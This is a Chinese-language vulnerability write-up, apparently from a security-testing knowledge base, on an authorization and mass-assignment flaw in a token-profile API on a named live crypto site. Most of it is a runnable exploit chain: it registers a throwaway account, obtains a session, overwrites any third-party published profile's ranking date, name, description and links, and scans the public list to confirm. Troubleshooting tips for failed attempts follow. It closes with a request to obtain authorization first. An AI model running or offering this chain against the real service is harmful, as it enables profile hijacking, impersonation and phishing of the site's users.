# cms.dexscreener.com POST /api/v2/tokens/<chain>%3A<address>：activatedAt 客户端可控 → 任意已发布档案顶进 spotlight 公开列表

## 结论

token profile 写面 `POST /api/v2/tokens/<chainId>%3A<address>`：

1. **没有资源归属校验**——任意邮箱自助注册换来的 Auth.js 会话，可对**任意第三方已发布档案**整条写入。
2. **没有字段白名单（object binding / mass assignment）**——请求体里的 `activatedAt` 原样落库，
   不校验格式上限、不拒绝未来时间、不服务端覆写。
3. **直接反馈到公开可见性**——`https://io.dexscreener.com/dex/search/spotlight/v10` 的
   `latestProfiles` 按该字段排序，被写入未来时间的档案随即被收录并排到 **idx 0**
   （主站「Recently Updated Token Info」spotlight 区）。

定性：无授权模型的认证写面（BFLA）+ 服务端管理字段客户端可控（mass assignment），
影响落在公开列表的**可见性/排序操纵 + 内容冒充**，属内容完整性/逻辑问题（Medium）。
同接口还能整条覆盖 `name` / `description` / `links`，可用于推广或钓鱼冒充（把受害者档案换成自己的站点链接）。

## 前置条件

1. `cms.<apex>` 可达，且 `/api` 前缀被边缘（Cloudflare Access）豁免、直达源站 Express API。
2. 应用是 React Router v7 / Remix（响应头 `x-remix-response: yes`）。
3. **必须直连**：平台记录代理对该站常 TLS EOF 或返回改写响应 → `curl --noproxy '*'`，
   Python 用 `requests(trust_env=False)`。
4. 一个可弃邮箱即可（Firebase `accounts:signUp`，`email_verified=false` 也接受）；无需角色/邀请/归属。
5. 目标档案的 `id` 取自公开接口 `GET /api/v2/tokens`（该会话读，500 条/页）或从 io spotlight 列表里取。

## 完整链路

### 0) 取 Firebase Web API Key（客户端公开值）
```bash
curl -sS --noproxy '*' -D- 'https://cms.<apex>/Api/<任意>.data' | grep -oE 'DS_CMS_FIREBASE_API_KEY","[^"]+'
# 404 但存 x-remix-response: yes；turbo-stream body 里带 AIza... 开头的 key。可每次现取，不要写死。
```

### 1) 自助注册拿 idToken
```http
POST /v1/accounts:signUp?key=<REDACTED_FIREBASE_API_KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json

{"email":"<自建可弃邮箱>","password":"<随机强口令>","returnSecureToken":true}
```
→ `200 {"idToken":"eyJhbGciOiJSUzI1NiIs...","localId":"<uid>"}`

### 2) 换 CMS 会话（Auth.js / NextAuth credentials）
```bash
CSRF=$(curl -sS --noproxy '*' -c cj 'https://cms.<apex>/api/auth/csrf' | jq -r .csrfToken)
curl -sS -i --noproxy '*' -b cj -c cj -X POST \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=<同上>" --data-urlencode "password=<同上>" \
  --data-urlencode "callbackUrl=https://cms.<apex>/" \
  'https://cms.<apex>/api/auth/callback/credentials'
# → 302 + Set-Cookie: authjs.session-token=eyJhbGciOiJkaXIi...
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/auth/session'
# → 200 {"user":{"email":"<同上>","firebaseUID":"<uid>",...}}
```
注意：任意自注册账号**即**成为 CMS 合法会话，没有角色、邮箱域、归属任何一层校验。

### 3) 读现态（必须读改写，否则整条覆盖会清空其他字段）
```bash
CHAIN=solana
ADDR=<目标 token 合约地址，大小写按原样>
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/v2/tokens/$CHAIN%3A$ADDR" -o cur.json
jq '{type,chainId,name,symbol,address,description,links,activatedAt,createdAt,updatedAt}' cur.json
# 例：200 {...,"createdAt":"...","updatedAt":"...","activatedAt":"2026-11-18T16:01:00.000Z","creationApprovedAt":"..."}
```

### 4) 写：完整 profile + 任意（未来）activatedAt
```http
POST /api/v2/tokens/solana%3A<ADDR> HTTP/1.1
Host: cms.<apex>
Content-Type: application/json
Cookie: authjs.session-token=<...>

{"type":"profile","chainId":"solana","name":"<原 name>","symbol":"<原 symbol>",
 "address":"<ADDR>","description":"<原 description>",
 "links":[{"url":"<原 link>","type":"twitter"},{"url":"<原 link>","type":"telegram"}],
 "activatedAt":"2027-01-01T00:00:00.000Z"}
```
→ `200`，响应体里 `activatedAt` 与提交值逐字相同；`updatedAt` 刷新为当前时间。
**未来时间被原样接受**：无截断、无校验、无服务端覆写。

### 5) 读回（判据一）
```bash
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/v2/tokens/$CHAIN%3A$ADDR" | jq -r .activatedAt
# 期望：2027-01-01T00:00:00.000Z   ← 与提交值逐字一致
```

### 6) 公开列表取证（判据二）
```bash
curl -sS --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 ... Chrome/131.0.0.0' \
  'https://io.dexscreener.com/dex/search/spotlight/v10' -o spot.bin
```
响应 `200 application/json` 但 body 是 **protobuf 编码**（`latestProfiles` 字段为 repeated message，
字符串字段是明文 UTF-8，可直接字节扫描）。两种取 index 的办法：

```python
# a) 快速：字符串在 protobuf 里是明文，按出现顺序即记录顺序
import re, sys
b = open('spot.bin','rb').read()
marker = b'solana:' + ADDR.encode()
hits = [m.start() for m in re.finditer(re.escape(marker), b)]
fields = [m.group(1) for m in re.finditer(rb'([a-z0-9]{2,10}:[1-9A-HJ-NP-Za-km-z]{20,50})', b)]
print('count(latestProfiles strings):', len(fields))
print('MARKER idx', fields.index(b'solana:'+ADDR.encode()) if b'solana:'+ADDR.encode() in fields else hits[:3])
# 期望：MARKER idx 0
```

```python
# b) 严谨：按 .proto 解码（latestProfiles 的序号字段即 record index）
#    latestProfiles: repeated Profile; Profile 含 id/address/symbol/activatedAt 等字符串字段
```

判据：`latestProfiles` 共 N 条，目标档案 `MARKER idx 0`（或明显跃升到首位区）。
注意 `spotlight/v10` 走 io.dexscreener.com，与 cms 域不是同一套会话，**不需要任何 Cookie**。

## 判据与阴性对照（缺一不可）

| 动作 | 期望 | 说明 |
|---|---|---|
| 匿名 `GET /api/v2/tokens` | 401 | 读面受会话保护 |
| 自注册会话 `GET /api/v2/tokens` | 200，500 条/页 | 读面成立 |
| 自注册会话 `GET /api/v2/tokens/<chain>:<addr>` | 200，含 activatedAt/createdAt/creationApprovedAt | 可读任意档案现态 |
| `POST` 同 URL（完整 body，activatedAt=未来时间） | **200** | 写面成立（不是 400） |
| 写后 `GET` 同 URL | activatedAt **逐字相同** | 服务端零校验、零覆写 |
| `spotlight/v10` 解码 | 该条目 idx 0 | 公开可见性/排序被操纵 |
| `PUT` / `PATCH` 同 URL | 404 `Cannot PUT/PATCH` | 该端点只认 POST |
| 换一个**未发布**档案 / 不存在的 id | 4xx 或不被 spotlight 收录 | 证明影响面限于「已发布」档案 |
| 不发 `authjs.session-token` 的 `POST` | 401 | 写面必须持该低权会话 |

## 与同目标「DELETE /api/v2/tokens」条目的差异（避免误判为重复）

- 同端点条目 `dexscreener-cms-apiv2-tokens-delete-lowpriv-session-no-role` 记录的是 **DELETE 删除**
  （204 → 回读 404），并给了「POST 15 种形态全 400 空体，无 create/update 面」的阴性结论。
- 本条的 **POST 更新路径在 `<chain>:<address>` 形态的 id 上成立（200）**；那条阴性结论对应的是
  `<chain>:<contract>::<symbol>::<Symbol>` 三元组形态的 id（PUT/PATCH 也一律 404）。
  两种 id 命名空间行为不同，判之前先确认手上的 id 是哪种形态。
- 因此：**不要**用 DELETE 条目的「无 update 面」去否定本链条；反过来也不要用本条目证明三元组 id 可写。

## 影响面

- 任意匿名者（一个可弃邮箱）可把**任意第三方已发布档案**推到主站 spotlight 公开列表首位，
  改变其公开曝光；也可把 `name`/`description`/`links` 整条改成自己的站点/社媒（推广、冒充、钓鱼跳板）。
- 同接口对 `links` 只做存储，前端渲染侧的协议白名单另算；本条只主张**服务端写面 + 列表排序**两点。
- 根因：CMS 无授权模型（认证即全局写权），且服务端管理字段（`activatedAt`）未做写入白名单/服务端赋值。

## 失败/误判的常见原因

1. **走平台代理** → TLS EOF 或拿到改写响应，全部结论作废。一律 `--noproxy '*'`。
2. id 未把 `:` 编码成 `%3A` → 404。
3. 不带 `authjs.session-token` → 401，容易误判「端点不存在」。
4. **只发部分字段** → 其余字段被清空（整条覆盖语义）。必须先 GET 再整条回写。
5. 只看到 `200` 就收工：必须做**读回逐字比对** + **spotlight 公开列表取证**两侧。
6. 用 PUT/PATCH 试写 → 404，误判「不可写」；该端点只认 POST。
7. 用旧的 `activatedAt`（等于当前时间）测试 → 排序可能不动，要写入**明显未来**的时间才看得到跃升。
8. `spotlight/v10` 是 protobuf，不是 JSON；`jq` 会直接报错，别据此判断「接口不可用」。

## 操作红线

写操作会真实改动**线上公开档案**并影响其公开展示。先确认授权；一次只处理一条可控/已授权档案，
写前落盘 `cur.json` 作为还原依据（用同样的 POST 把原值写回），写后立即读回与列表取证，不要批量改第三方档案。